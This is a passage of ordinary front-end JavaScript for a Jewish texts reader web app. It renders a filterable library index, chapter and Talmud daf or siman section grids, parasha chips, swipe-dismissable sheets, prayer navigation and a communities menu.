            return nodes.map((node) => {
                if (shouldHideLibraryNode(node)) {
                    return '';
                }

                if (!libraryNodeMatchesFilter(node, filterValue)) {
                    return '';
                }

                const labels = getLibraryNodeLabels(node);
                const children = getLibraryNodeChildren(node);
                const hasChildren = children.length > 0;

                if (hasChildren) {
                    const childrenMarkup = buildLibraryIndexMarkup(children, filterValue, depth + 1, maxDepth);
                    if (!childrenMarkup) return '';

                    const summaryClass = depth === 0
                        ? 'font-semibold text-slate-700 hover:text-navy'
                        : 'text-slate-600 hover:text-navy';

                    return `
                        <details class="library-tree-node group ${depth === 0 ? 'mb-1' : ''}">
                            <summary class="library-tree-summary cursor-pointer list-none ${summaryClass}">
                                ${escapeHtml(labels.display || labels.en || labels.he || t('shell.category'))}
                            </summary>
                            <div class="library-tree-children mt-1 space-y-1">${childrenMarkup}</div>
                        </details>
                    `;
                }

                const ref = resolveLibraryNodeRef(node);
                if (!ref) return '';

                const encodedRef = encodeURIComponent(ref);
                const encodedTitle = encodeURIComponent(labels.en || labels.display || ref);
                const textClass = depth <= 1 ? 'text-slate-700' : 'text-slate-600';
                const alignClass = isRtlMode() ? 'text-end' : 'text-start';
                const leafDisplay = isHebrewMode()
                    ? (labels.display || labels.en || labels.he || ref)
                    : withHebrewBookName(labels.display || labels.en || labels.he || ref);

                return `
                    <button type="button"
                        class="library-node-open block w-full ${alignClass} px-2 py-1 rounded-sm hover:bg-slate-100 transition text-sm ${textClass}"
                        data-ref="${encodedRef}"
                        data-title="${encodedTitle}">
                        ${escapeHtml(leafDisplay)}
                    </button>
                `;
            }).join('');
        }

        // The tree is a pure function of (data, filter, language), so each
        // region is rebuilt only when one of those three changes -- opening
        // the Texts menu used to rebuild and re-parse both regions every time
        // and collapsed whatever the reader had expanded. The Texts-menu tree
        // (depth 5, ~10k nodes) is also built only when the menu is opened,
        // not at startup while it is hidden.
        let libraryIndexSidebarKey = null;
        let libraryIndexModalKey = null;

        function renderLibraryIndexViews({ modal = false } = {}) {
            if (!libraryIndexData) return;
            const filterValue = normalizeLibraryFilterValue(libraryIndexFilterInput?.value || '');
            const renderKey = `${isHebrewMode() ? 'he' : 'en'}|${filterValue}`;
            const empty = `<p class="text-xs italic text-slate-400">${t('shell.no_matching_topics_found')}</p>`;

            if (libraryIndexSidebar && renderKey !== libraryIndexSidebarKey) {
                libraryIndexSidebarKey = renderKey;
                libraryIndexSidebar.innerHTML = buildLibraryIndexMarkup(libraryIndexData, filterValue, 0, 3) || empty;
            }
            libraryIndexSidebar?.setAttribute('aria-busy', 'false');

            if (modal && libraryIndexModal) {
                if (renderKey !== libraryIndexModalKey) {
                    libraryIndexModalKey = renderKey;
                    libraryIndexModal.innerHTML = buildLibraryIndexMarkup(libraryIndexData, filterValue, 0, 5) || empty;
                }
                libraryIndexModal.setAttribute('aria-busy', 'false');
            }
        }

        function textsMenuIsOpen() {
            return document.getElementById('textsMenuModal')?.classList.contains('flex') === true;
        }

        async function loadLibraryIndexViews(attempt = 0, { modal = false } = {}) {
            if (!libraryIndexData) {
                try {
                    const response = await regionFetch('/api/library/index');
                    if (!response.ok) throw new Error('Failed to fetch library index');
                    const data = await response.json();
                    libraryIndexData = [];
                    if (Array.isArray(data)) libraryIndexData = data;
                    else if (Array.isArray(data?.contents)) libraryIndexData = data.contents;
                } catch {
                    libraryIndexSidebarKey = null;
                    libraryIndexModalKey = null;
                    failListRegions(modal ? [libraryIndexSidebar, libraryIndexModal] : [libraryIndexSidebar],
                        t('shell.couldnt_load_the_library_index_check'),
                        (next) => loadLibraryIndexViews(next, { modal }), attempt);
                    return;
                }
            }
            renderLibraryIndexViews({ modal: modal || textsMenuIsOpen() });
        }

        if (libraryIndexFilterInput) {
            // One rebuild per pause in typing, not one per keystroke.
            let libraryFilterTimer = 0;
            libraryIndexFilterInput.addEventListener('input', () => {
                clearTimeout(libraryFilterTimer);
                libraryFilterTimer = setTimeout(() => renderLibraryIndexViews({ modal: textsMenuIsOpen() }), 120);
            });
        }

        if (libraryIndexFilterClear) {
            libraryIndexFilterClear.addEventListener('click', () => {
                if (libraryIndexFilterInput) {
                    libraryIndexFilterInput.value = '';
                    renderLibraryIndexViews({ modal: textsMenuIsOpen() });
                }
            });
        }

        function setActiveLibraryNode(activeButton) {
            const activeRef = String(activeButton?.dataset?.ref || '').trim();
            const activeTitle = String(activeButton?.dataset?.title || '').trim();

            document.querySelectorAll('.library-node-open.library-node-active').forEach((node) => {
                node.classList.remove('library-node-active');
            });

            if (!activeRef && !activeTitle) return;

            document.querySelectorAll('.library-node-open').forEach((node) => {
                const nodeRef = String(node.dataset.ref || '').trim();
                const nodeTitle = String(node.dataset.title || '').trim();
                const matches = (activeRef && nodeRef === activeRef) || (activeTitle && nodeTitle === activeTitle);
                if (matches) {
                    node.classList.add('library-node-active');
                }
            });
        }

        function bindLibraryIndexClicks(container) {
            if (!container) return;
            container.addEventListener('click', async (e) => {
                const button = /** @type {Element} */ (e.target).closest('.library-node-open');
                if (!button) return;

                setActiveLibraryNode(button);

                const ref = decodeURIComponent(button.dataset.ref || '');
                const title = decodeURIComponent(button.dataset.title || '');
                if (!ref && !title) return;
                closeTextsMenu();

                const candidates = [ref, title].filter(Boolean);
                for (const candidate of candidates) {
                    try {
                        const target = await resolveSearchTarget(candidate);
                        if (target && await openSearchTarget(target, candidate)) {
                            return;
                        }
                    } catch {
                        // Fallback to direct read below.
                    }
                }

                await readText(ref || title);
            });
        }

        bindLibraryIndexClicks(libraryIndexSidebar);
        bindLibraryIndexClicks(libraryIndexModal);

        // ─── TEXTS MENU FUNCTIONS ───────────────────────────────────────────
        function openTextsMenu() {
            closeMobilePanels();
            closeReaderSettingsPanel();
            const modal = document.getElementById('textsMenuModal');
            modal.classList.add('flex');
            presentEl(modal, modalMotion(modal));
            renderSiddurMenus();
            void loadCommunitiesMenu();
            void loadLibraryIndexViews(0, { modal: true });
        }

        function closeTextsMenu() {
            const modal = document.getElementById('textsMenuModal');
            dismissEl(modal, { ...modalMotion(modal), onHidden: () => modal.classList.remove('flex') });
        }

        function closeChapterGrid() {
            if (!chapterGridModal) return;
            // Exit first; the native close() must wait (closing a <dialog> drops it
            // out of the top layer at once). The render code re-sets the grid's
            // layout classes on every open, so clearing them can wait as well.
            dismissEl(chapterGridModal, {
                ...pickerMotion(chapterGridModal),
                onHidden: afterChapterGridHidden,
            });
        }

        function afterChapterGridHidden() {
            chapterGridModal.classList.remove('flex');
            chapterGridItems?.classList.remove('chapter-grid-items-prayer', 'chapter-grid-items-sectioned', 'chapter-grid-items-numbers');
            if (chapterGridModal.open) chapterGridModal.close();
        }

        // Sheets (phones, upright tablets): a picker follows a drag on its
        // header (handle, title and subtitle alike) and a pull-down from the
        // top of its list. Let go far or fast enough and it leaves the way it
        // came, at the finger's speed; otherwise it springs back. Same feel as
        // the calendar sheet (calendar-detail.js).
        function wireSheetDrag(sheetModal, { isOpen, onGone }) {
            const card = sheetModal?.querySelector(':scope > div');
            const grip = card?.querySelector('.chapter-grid-header');
            const list = card?.querySelector('.overflow-y-auto');
            if (!card || !grip || !list) return;
            const HYSTERESIS = 6;
            const DECELERATION = 0.998;
            const spring = (d, b = 0) => window.ShelahMotion?.appleSpring?.(d, b) ?? { stiffness: 300, damping: 34, mass: 1 };
            let y = 0;
            let drag = null;
            let motion = null;
            let scrim = '';

            const setY = (value) => {
                y = value;
                card.style.transform = value ? `translateY(${value}px)` : '';
                const shown = Math.round(100 * Math.min(Math.max(1 - Math.max(value, 0) / (card.offsetHeight || 1), 0), 1));
                sheetModal.style.backgroundColor = value > 0 && scrim ? `color-mix(in srgb, ${scrim} ${shown}%, transparent)` : '';
            };
            const stop = () => { motion?.stop?.(); motion = null; };

            const begin = (pointY) => {
                if (!pickerIsSheet() || !isOpen() || sheetModal.classList.contains('is-hiding')) return false;
                stop();
                if (!y) scrim = getComputedStyle(sheetModal).backgroundColor;
                drag = { y0: pointY, base: y, active: false, samples: [{ t: performance.now(), y: pointY }] };
                return true;
            };
            const move = (pointY) => {
                if (!drag) return false;
                if (!drag.active) {
                    if (Math.abs(pointY - drag.y0) < HYSTERESIS) return false;
                    drag.active = true;
                    drag.y0 = pointY; // engage without a jump
                }
                let target = drag.base + (pointY - drag.y0);
                if (target < 0) target = -((-target * 300 * 0.55) / (300 + 0.55 * -target)); // soft ceiling
                setY(target);
                const now = performance.now();
                drag.samples.push({ t: now, y: pointY });
                while (drag.samples.length > 2 && now - drag.samples[0].t > 120) drag.samples.shift();
                return true;
            };
            const end = () => {
                const d = drag;
                drag = null;
                if (!d?.active) return;
                const first = d.samples[0];
                const last = d.samples[d.samples.length - 1];
                const velocity = ((last.y - first.y) / Math.max(last.t - first.t, 1)) * 1000; // px/s, + is down
                const height = card.offsetHeight || 1;
                const projected = y + (velocity / 1000) * DECELERATION / (1 - DECELERATION);
                const leave = projected > height * 0.4;
                const done = () => {
                    motion = null;
                    if (!leave) { setY(0); return; }
                    sheetModal.classList.add('hidden');
                    onGone();
                    setY(0);
                };
                motion = window.ShelahMotion?.springValue?.(y, leave ? height : 0, leave ? spring(0.34) : spring(0.4, 0.12), {
                    velocity, onUpdate: setY, onComplete: done,
                }) ?? null;
                if (!motion) done();
            };

            grip.addEventListener('pointerdown', (e) => {
                if (e.button > 0 || /** @type {Element} */ (e.target).closest('button') || !begin(e.clientY)) return;
                try { grip.setPointerCapture(e.pointerId); } catch { /* pointer already gone */ }
            });
            grip.addEventListener('pointermove', (e) => { if (drag) move(e.clientY); });
            grip.addEventListener('pointerup', end);
            grip.addEventListener('pointercancel', end);

            // A pull-down from the top of the list also dismisses, like iOS
            // sheets; the browser would claim it as scroll, so touch events.
            list.addEventListener('touchstart', (e) => {
                if (list.scrollTop > 0 || e.touches.length !== 1) return;
                begin(e.touches[0].clientY);
            }, { passive: true });
            list.addEventListener('touchmove', (e) => {
                if (!drag) return;
                const pointY = e.touches[0].clientY;
                if (!drag.active && (list.scrollTop > 0 || pointY - drag.y0 < -HYSTERESIS)) { drag = null; return; }
                if (move(pointY) && e.cancelable) e.preventDefault();
            }, { passive: false });
            list.addEventListener('touchend', end);
            list.addEventListener('touchcancel', end);
        }

        wireSheetDrag(chapterGridModal, {
            isOpen: () => Boolean(chapterGridModal?.open),
            onGone: afterChapterGridHidden,
        });
        const libraryCategorySheet = document.getElementById('libraryCategoryModal');
        wireSheetDrag(libraryCategorySheet, {
            isOpen: () => !libraryCategorySheet.classList.contains('hidden'),
            onGone: () => {
                libraryCategorySheet.classList.remove('flex');
                openLibraryCategoryKey = null;
            },
        });

        // <dialog> closes on Escape natively; keep that path routed through
        // closeChapterGrid() (not the raw native close) so the class cleanup
        // above always runs -- this modal previously had no Escape-to-close
        // at all, so this keeps that same single code path as the only way
        // it closes, just adding Escape as a trigger for it.
        chapterGridModal?.addEventListener('cancel', (e) => {
            e.preventDefault();
            closeChapterGrid();
        });

        function _openChapterGridDialog() {
            // Un-hidden before showModal() so focus can move into the dialog; the
            // entrance then replays from its start state within the same task.
            const wasOpen = chapterGridModal.open && !chapterGridModal.classList.contains('is-hiding');
            chapterGridModal.classList.remove('hidden');
            chapterGridModal.classList.add('flex');
            if (!chapterGridModal.open) chapterGridModal.showModal();
            if (!wasOpen) presentEl(chapterGridModal, { ...pickerMotion(chapterGridModal), replay: true });
        }

        function renderChapterGridParashaStrip(bookName) {
            if (!chapterGridParashaStrip) return;

            const normalizedBook = normalizeChapterGridBookName(bookName);
            const parashaEntries = Array.isArray(TORAH_PARASHA_BY_BOOK[normalizedBook])
                ? TORAH_PARASHA_BY_BOOK[normalizedBook]
                : [];

            if (!parashaEntries.length) {
                chapterGridParashaStrip.classList.add('hidden');
                chapterGridParashaStrip.innerHTML = '';
                return;
            }

            const chips = parashaEntries
                .map((entry) => {
                    const chapterNum = Number(entry?.chapter || 0);
                    if (!Number.isFinite(chapterNum) || chapterNum < 1) return '';

                    const ref = `${normalizedBook} ${chapterNum}`;
                    const nameEn = String(entry?.name || '').trim() || `${t('shell.chapter')} ${chapterNum}`;
                    const nameHe = PARASHA_HE_MAP[nameEn] || nameEn;
                    const label = isHebrewMode() ? nameHe : ownNameOr(nameEn);
                    // Where the portion actually starts ("4:21" / "ד׳:כ״א").
                    const startLang = isHebrewMode() ? 'he' : 'en';
                    const startLabel = hebrewRef
                        ? hebrewRef.parashaStartLabel(entry, startLang)
                        : String(chapterNum);
                    const chapterLabel = t('shell.parasha_starts_at', { start: startLabel });
                    const compactChapterLabel = startLabel;

                    return `
                        <button type="button"
                            class="chapter-grid-parasha-link"
                            data-ref="${escapeHtml(ref)}"
                            title="${escapeHtml(chapterLabel)}">
                            <span class="chapter-grid-parasha-name">${escapeHtml(label)}</span>
                            <span class="chapter-grid-parasha-meta">${escapeHtml(compactChapterLabel)}</span>
                        </button>
                    `;
                })
                .filter(Boolean)
                .join('');

            if (!chips) {
                chapterGridParashaStrip.classList.add('hidden');
                chapterGridParashaStrip.innerHTML = '';
                return;
            }

            chapterGridParashaStrip.innerHTML = chips;
            chapterGridParashaStrip.classList.remove('hidden');
        }

        // How to redraw the chapter grid on screen in a new language (set by
        // whichever opened it; an open <dialog> redraws without replaying).
        let relabelChapterGrid = null;

        function relabelOpenChapterGrid() {
            if (chapterGridModal?.open && !chapterGridModal.classList.contains('is-hiding')) relabelChapterGrid?.();
        }

        // A book or work's name for a picker title, in the language on screen.
        function pickerTitleName(title) {
            if (isHebrewMode()) return getHebrewBookDisplayName(title);
            return localizeReferenceOther(title);
        }

        function openChapterGrid(book, chapterCount) {
            if (!chapterGridModal || !chapterGridItems) return;

            const safeBook = String(book || '').trim();
            const safeCount = Number(chapterCount || 0);
            if (!safeBook || !Number.isFinite(safeCount) || safeCount < 1) return;

            relabelChapterGrid = () => openChapterGrid(book, chapterCount);
            if (chapterGridTitle) {
                chapterGridTitle.textContent = t('shell.book_sections_title', { book: pickerTitleName(safeBook) });
            }
            if (chapterGridSubtitle) {
                chapterGridSubtitle.textContent = t('shell.select_chapter_to_open');
            }

            renderChapterGridParashaStrip(safeBook);

            // The chapter on screen, if this book is open, is marked current.
            const refKey = (value) => String(value || '').replace(/[._]+/g, ' ').trim().toLowerCase();
            const view = appState.currentView;
            const openKey = view?.type === 'text' ? refKey(view.value) : '';
            const items = Array.from({ length: safeCount }, (_, idx) => idx + 1)
                .map((chapterNum) => {
                    const ref = `${safeBook} ${chapterNum}`;
                    const current = openKey && refKey(ref) === openKey;
                    return `
                        <button type="button"
                            class="chapter-grid-item${current ? ' is-current' : ''}"
                            ${current ? 'aria-current="true"' : ''}
                            data-ref="${escapeHtml(ref)}">
                            <span class="chapter-grid-item-number">${chapterNum}</span>
                            <span class="chapter-grid-item-label">${escapeHtml(t('shell.chapter'))}</span>
                        </button>
                    `;
                })
                .join('');

            // Plain chapter numbers: a compact sheet of numerals (the word
            // "Chapter" stays for screen readers only).
            chapterGridItems.classList.add('chapter-grid-items-numbers');
            chapterGridItems.innerHTML = items;
            _openChapterGridDialog();
        }

        function getReferenceGridItemLabel(indexTitle, ref, index) {
            const safeRef = String(ref || '').replace(/\s+/g, ' ').trim();
            if (!safeRef) {
                return t('shell.section_number', { n: index + 1 });
            }

            const safeTitle = String(indexTitle || '').replace(/\s+/g, ' ').trim();
            if (!safeTitle) return safeRef;

            const lowerRef = safeRef.toLowerCase();
            const lowerTitle = safeTitle.toLowerCase();

            const localizeDafInLabel = (label) => {
                if (!isHebrewMode()) return label;
                return String(label || '').replace(/\b(\d+)([ab])(?::(\d+))?\b/gi, (_, page, side, line) => {
                    const lineSuffix = line ? `:${line}` : '';
                    return localizeDafToken(`${page}${side}${lineSuffix}`);
                });
            };

            if (!lowerRef.startsWith(lowerTitle)) {
                return localizeDafInLabel(safeRef);
            }

            const trimmed = safeRef.slice(safeTitle.length).replace(/^,\s*/, '').trim();
            return localizeDafInLabel(trimmed || safeRef);
        }

        function isTalmudReferenceLabel(ref) {
            return /\b\d+[ab](?::\d+)?\b/i.test(String(ref || ''));
        }

        function isPrayerReferenceGridTitle(indexTitle, refs = []) {
            const title = String(indexTitle || '').toLowerCase();
            const prayerTitleHit = /(siddur|machzor|haggadah|selichot|kinnot|tefill|prayer)/i.test(title);
            if (prayerTitleHit) return true;
            if (!Array.isArray(refs) || !refs.length) return false;
            return refs.some((ref) => /(siddur|machzor|haggadah|selichot|kinnot|tefill|prayer)/i.test(String(ref || '')));
        }

        function applyPrayerGridSizeClass() {
            if (!chapterGridItems) return;
            if (!chapterGridItems.classList.contains('chapter-grid-items-prayer')) return;
            // Prayer selection buttons stay medium-sized by design.
        }

        /** Convert daf string "2a"/"13b" to a numeric key for range comparisons. */
        function _dafToKey(daf) {
            const m = /^(\d+)([ab])$/i.exec(String(daf || '').trim());
            if (!m) return -1;
            return Number.parseInt(m[1], 10) * 2 + (m[2].toLowerCase() === 'a' ? 0 : 1);
        }

        /** Build a chapter-section lookup from API sections data. */
        function _buildSectionLookup(sections) {
            // sections: [{label, fromDaf, toDaf}, ...]
            return sections
                .filter((s) => s?.fromDaf && s.toDaf)
                .map((s) => ({
                    label: String(s.label || '').trim(),
                    fromKey: _dafToKey(s.fromDaf),
                    toKey: _dafToKey(s.toDaf),
                    fromDaf: String(s.fromDaf).toLowerCase(),
                    toDaf: String(s.toDaf).toLowerCase(),
                }))
                .filter((s) => s.fromKey >= 0 && s.toKey >= 0);
        }

        /** Return the section label for a given daf key, or '' if not found. */
        function _getSectionForDaf(dafKey, lookup, isHebrew) {
            if (!lookup?.length) return '';
            const hit = lookup.find((s) => dafKey >= s.fromKey && dafKey <= s.toKey);
            if (!hit) return '';
            const fromToken = isHebrew ? localizeDafToken(hit.fromDaf) : hit.fromDaf;
            const toToken = isHebrew ? localizeDafToken(hit.toDaf) : hit.toDaf;
            const range = `${fromToken}–${toToken}`;
            const sectionLabel = isHebrew ? localizeTalmudSectionLabel(hit.label) : hit.label;
            return `${sectionLabel} (${range})`;
        }

        /** Extract the leading siman/section number from a ref remainder, or -1. */
        function _sectionKeyFromRef(remainder) {
            const m = /^(\d+)/.exec(String(remainder || '').trim());
            return m ? Number.parseInt(m[1], 10) : -1;
        }

        /** Build a section lookup for numeric-siman works (Shulchan Arukh, Mishneh
         *  Torah, etc. — via alts.Topic) from {label, heLabel, fromSection, toSection}. */
        function _buildNumericSectionLookup(sections) {
            return sections
                .filter((s) => s && Number.isFinite(s.fromSection) && Number.isFinite(s.toSection))
                .map((s) => ({
                    label: String(s.label || '').trim(),
                    heLabel: String(s.heLabel || s.label || '').trim(),
                    fromKey: s.fromSection,
                    toKey: s.toSection,
                }))
                .filter((s) => s.fromKey >= 0 && s.toKey >= 0);
        }

        /** Return the section label for a given siman number, or '' if not found. */
        function _getSectionForNumber(numKey, lookup, isHebrew) {
            if (!lookup?.length || numKey < 0) return '';
            const hit = lookup.find((s) => numKey >= s.fromKey && numKey <= s.toKey);
            if (!hit) return '';
            const label = isHebrew ? (hit.heLabel || hit.label) : hit.label;
            return `${label} (${hit.fromKey}–${hit.toKey})`;
        }

        function openReferenceGrid(indexTitle, refs, sections) {
            if (!chapterGridModal || !chapterGridItems) return;

            const safeTitle = String(indexTitle || '').replace(/\s+/g, ' ').trim();
            const normalizedRefs = Array.isArray(refs)
                ? refs.map((ref) => String(ref || '').replace(/\s+/g, ' ').trim()).filter(Boolean)
                : [];
            // A large flat (ungrouped) list is a real UX regression — only allow the
            // full count through when section-grouping data lets it render in groups.
            const hasSections = Array.isArray(sections) && sections.length > 0;
            const visibleRefs = normalizedRefs.slice(0, hasSections ? 800 : 200);
            const talmudMode = visibleRefs.some((ref) => isTalmudReferenceLabel(ref));
            const prayerMode = isPrayerReferenceGridTitle(safeTitle, visibleRefs);
            // Sections come in two shapes depending on the work: Talmud daf ranges
            // ({fromDaf,toDaf}, from alts.Chapters) or numeric siman ranges
            // ({fromSection,toSection}, from alts.Topic — Shulchan Arukh, Mishneh
            // Torah, etc). Grouping is enabled whenever either is present, not just
            // for Talmud — daf/numeric parsing stays separate below via talmudMode.
            let sectionLookup = [];
            if (hasSections) sectionLookup = talmudMode ? _buildSectionLookup(sections) : _buildNumericSectionLookup(sections);

            if (!safeTitle || normalizedRefs.length < 2) {
                return;
            }

            relabelChapterGrid = () => openReferenceGrid(indexTitle, refs, sections);
            setReferenceGridHeading(safeTitle, talmudMode);

            if (chapterGridParashaStrip) {
                chapterGridParashaStrip.classList.add('hidden');
                chapterGridParashaStrip.innerHTML = '';
            }

            chapterGridItems.classList.remove('chapter-grid-items-numbers');
            chapterGridItems.classList.toggle('chapter-grid-items-prayer', prayerMode);
            chapterGridItems.classList.toggle('chapter-grid-items-sectioned', sectionLookup.length > 0);
            applyPrayerGridSizeClass();

            chapterGridItems.innerHTML = sectionLookup.length
                ? referenceGridSectionedMarkup(safeTitle, visibleRefs, talmudMode, sectionLookup)
                : referenceGridFlatMarkup(safeTitle, visibleRefs, talmudMode);
            _openChapterGridDialog();
        }

        function setReferenceGridHeading(safeTitle, talmudMode) {
            if (chapterGridTitle) {
                chapterGridTitle.textContent = t('shell.segment_sections_title', { title: pickerTitleName(safeTitle) });
            }
            if (chapterGridSubtitle) {
                chapterGridSubtitle.textContent = t(talmudMode ? 'shell.select_daf_or_section_to_open' : 'shell.select_section_to_open');
            }
        }

        // What follows the index title in a ref: "Berakhot 2a:3" -> "2a:3".
        function referenceGridRemainder(safeTitle, targetRef) {
            if (safeTitle && targetRef.toLowerCase().startsWith(safeTitle.toLowerCase())) {
                return targetRef.slice(safeTitle.length).replace(/^[,\s]+/, '').trim();
            }
            return targetRef;
        }

        function dafOfRemainder(remainder) {
            const dafMatch = /^(\d+[ab])/i.exec(remainder);
            return dafMatch ? dafMatch[1].toLowerCase() : '';
        }

        function dafGroupLabel(dafStr) {
            return t('shell.daf_label', { daf: isHebrewMode() ? localizeDafToken(dafStr) : dafStr });
        }

        function referenceGridItemMarkup(safeTitle, targetRef, idx) {
            const label = getReferenceGridItemLabel(safeTitle, targetRef, idx);
            return `
                <button type="button"
                    class="chapter-grid-item"
                    data-ref="${escapeHtml(targetRef)}"
                    title="${escapeHtml(label)}">
                    <span class="chapter-grid-item-number">${escapeHtml(label)}</span>
                </button>
            `;
        }

        function referenceGridSectionLabel(remainder, talmudMode, sectionLookup) {
            if (talmudMode) {
                const dafStr = dafOfRemainder(remainder);
                const dafKey = _dafToKey(dafStr);
                if (dafKey >= 0) return _getSectionForDaf(dafKey, sectionLookup, isHebrewMode());
                return dafStr ? dafGroupLabel(dafStr) : t('shell.unsorted');
            }
            const numKey = _sectionKeyFromRef(remainder);
            return _getSectionForNumber(numKey, sectionLookup, isHebrewMode()) || t('shell.unsorted');
        }

        // Refs grouped under their section headings (daf ranges or siman ranges).
        function referenceGridSectionedMarkup(safeTitle, visibleRefs, talmudMode, sectionLookup) {
            const groups = [];
            let group = null;

            visibleRefs.forEach((targetRef, idx) => {
                const remainder = referenceGridRemainder(safeTitle, targetRef);
                const sectionLabel = referenceGridSectionLabel(remainder, talmudMode, sectionLookup);
                if (!group || group.label !== sectionLabel) {
                    group = { label: sectionLabel, items: [] };
                    groups.push(group);
                }
                group.items.push(referenceGridItemMarkup(safeTitle, targetRef, idx));
            });

            return groups.map((entry) => `
                <section class="chapter-grid-section-block">
                    <div class="chapter-grid-group-label">${escapeHtml(entry.label)}</div>
                    <div class="chapter-grid-section-items">
                        ${entry.items.join('')}
                    </div>
                </section>
            `).join('');
        }

        // Refs in one flat list; Talmud refs get a label whenever the daf changes.
        function referenceGridFlatMarkup(safeTitle, visibleRefs, talmudMode) {
            const items = [];
            let lastGroupLabel = '';

            visibleRefs.forEach((targetRef, idx) => {
                if (talmudMode) {
                    const dafStr = dafOfRemainder(referenceGridRemainder(safeTitle, targetRef));
                    const groupLabel = dafStr ? dafGroupLabel(dafStr) : '';
                    if (groupLabel && groupLabel !== lastGroupLabel) {
                        items.push(`<div class="chapter-grid-group-label">${escapeHtml(groupLabel)}</div>`);
                        lastGroupLabel = groupLabel;
                    }
                }
                items.push(referenceGridItemMarkup(safeTitle, targetRef, idx));
            });

            return items.join('');
        }

        async function fetchIndexLeafRefs(indexTitle) {
            const normalizedTitle = String(indexTitle || '').replace(/\s+/g, ' ').trim();
            if (!normalizedTitle) return [];

            const cacheKey = normalizeLibraryLookupKey(normalizedTitle) || normalizedTitle.toLowerCase();
            if (indexLeafRefCache.has(cacheKey)) {
                return indexLeafRefCache.get(cacheKey);
            }

            try {
                // 800 matches the backend's own raised cap (routes_library.py) — large
                // works like Shulchan Arukh, Orach Chayim (697 simanim) were silently
                // truncated at the old 180/260 limits before section-grouping existed.
                const params = new URLSearchParams({ title: normalizedTitle, max: '800' });
                const resp = await fetch(`/api/library/leaf-refs?${params.toString()}`);
                if (!resp.ok) {
                    indexLeafRefCache.set(cacheKey, []);
                    indexSectionsCache.set(cacheKey, []);
                    return [];
                }

                const payload = await resp.json();
                const refs = Array.isArray(payload?.refs)
                    ? payload.refs.map((ref) => String(ref || '').replace(/\s+/g, ' ').trim()).filter(Boolean)
                    : [];
                const sections = Array.isArray(payload?.sections) ? payload.sections : [];
                indexLeafRefCache.set(cacheKey, refs);
                indexSectionsCache.set(cacheKey, sections);
                return refs;
            } catch {
                indexLeafRefCache.set(cacheKey, []);
                indexSectionsCache.set(cacheKey, []);
                return [];
            }
        }

        async function maybeOpenReferenceGrid(ref) {
            const indexTitle = shouldOpenReferenceGrid(ref);
            if (!indexTitle) return false;

            const leafRefs = await fetchIndexLeafRefs(indexTitle);
            if (!Array.isArray(leafRefs) || leafRefs.length < 2) {
                return false;
            }

            const cacheKey = normalizeLibraryLookupKey(indexTitle) || indexTitle.toLowerCase();
            const sections = indexSectionsCache.get(cacheKey) || [];
            openReferenceGrid(indexTitle, leafRefs, sections);
            return true;
        }

        // `rethrow`: a failed fetch throws (the menu shows Retry) instead of
        // quietly giving [].
        async function ensurePrayerListLoaded({ rethrow = false } = {}) {
            if (Array.isArray(textsCache.prayersList) && textsCache.prayersList.length) {
                return textsCache.prayersList;
            }

            try {
                const response = await regionFetch('/api/prayers/list');
                if (!response.ok) {
                    throw new Error('prayer list unavailable');
                }
                const prayers = await response.json();
                textsCache.prayersList = Array.isArray(prayers) ? prayers : [];
            } catch (err) {
                textsCache.prayersList = [];
                if (rethrow) throw err;
            }

            return textsCache.prayersList;
        }

        function normalizePrayerList(prayers) {
            if (!Array.isArray(prayers)) return [];
            const seen = new Set();
            const normalized = [];

            prayers.forEach((prayer) => {
                const name = String(prayer?.name || prayer?.title || '').trim();
                if (!name) return;

                const key = normalizeLibraryLookupKey(name) || name.toLowerCase();
                if (seen.has(key)) return;
                seen.add(key);

                normalized.push({
                    name,
                    source: String(prayer?.source || '').trim().toLowerCase(),
                });
            });
            return normalized.sort((a, b) => a.name.localeCompare(b.name, 'en', { sensitivity: 'base' }));
        }

        function getPrayerNavigationContext(prayerName) {
            const entries = normalizePrayerList(textsCache.prayersList || []);
            if (!entries.length) return null;

            const currentKey = normalizeLibraryLookupKey(prayerName);
            const index = entries.findIndex((entry) => normalizeLibraryLookupKey(entry.name) === currentKey);
            if (index < 0) return null;

            return {
                total: entries.length,
                index,
                current: entries[index],
                prev: entries[index - 1] || null,
                next: entries[index + 1] || null,
            };
        }

        function renderPrayerNavigation(prayerName) {
            const context = getPrayerNavigationContext(prayerName);
            if (!context) return '';

            const currentLabel = getPrayerDisplayName(context.current?.name || prayerName);
            const progressLabel = `${context.index + 1}/${context.total}`;

            const prevButton = context.prev
                ? `<button data-onclick="displayPrayer" data-onclick-arg="${encodeURIComponent(context.prev.name)}" data-onclick-encoding="uri" class="px-3 py-2 bg-slate-100 rounded-sm hover:bg-slate-200 text-slate-700 text-sm font-medium">${t('shell.previous')}: ${escapeHtml(getPrayerDisplayName(context.prev.name))}</button>`
                : '<span></span>';

            const nextButton = context.next
                ? `<button data-onclick="displayPrayer" data-onclick-arg="${encodeURIComponent(context.next.name)}" data-onclick-encoding="uri" class="px-3 py-2 bg-slate-100 rounded-sm hover:bg-slate-200 text-slate-700 text-sm font-medium">${t('shell.next')}: ${escapeHtml(getPrayerDisplayName(context.next.name))}</button>`
                : '<span></span>';

            return `
                <div class="mb-6 space-y-2">
                    <div class="flex items-center justify-between text-xs text-slate-500 font-semibold">
                        <span>${t('shell.prayer_navigation')}</span>
                        <span>${escapeHtml(progressLabel)}</span>
                    </div>
                    <div class="rounded-lg border border-slate-200 bg-slate-50 px-3 py-2 text-sm text-slate-700 font-medium">${escapeHtml(currentLabel)}</div>
                    <div class="flex items-center justify-between gap-2">${prevButton}${nextButton}</div>
                </div>
            `;
        }

        async function loadCommunitiesMenu(attempt = 0) {
            const list = document.getElementById('communitiesList');

            if (textsCache.communitiesList !== null) {
                populateCommunitiesListHTML(textsCache.communitiesList);
                return;
            }

            try {
                const response = await regionFetch('/api/communities/list');
                if (!response.ok) throw new Error('communities list unavailable');
                const communities = await response.json();
                textsCache.communitiesList = communities;
                populateCommunitiesListHTML(communities);
            } catch {
                failListRegions([list],
                    t('shell.couldnt_load_the_communities_check_your'),
                    loadCommunitiesMenu, attempt);
            }
        }

        function populateCommunitiesListHTML(communities) {
            const list = document.getElementById('communitiesList');
            let html = '';
            communities.forEach(community => {
                const name = community.name || '';
                const label = getCommunityDisplayName(name);
                const encodedName = encodeURIComponent(name);
                html += `<button data-onclick="displayCommunity" data-onclick-arg="${encodedName}" data-onclick-encoding="uri" class="block w-full text-start px-3 py-2 rounded-sm hover:bg-[var(--control-bg-hover)] transition text-slate-700 hover:text-[var(--ink-heading)]">${escapeHtml(label)}</button>`;
            });
            list.innerHTML = html;
            list.setAttribute('aria-busy', 'false');
            applyStaticHebrewFallbackTranslations();
        }

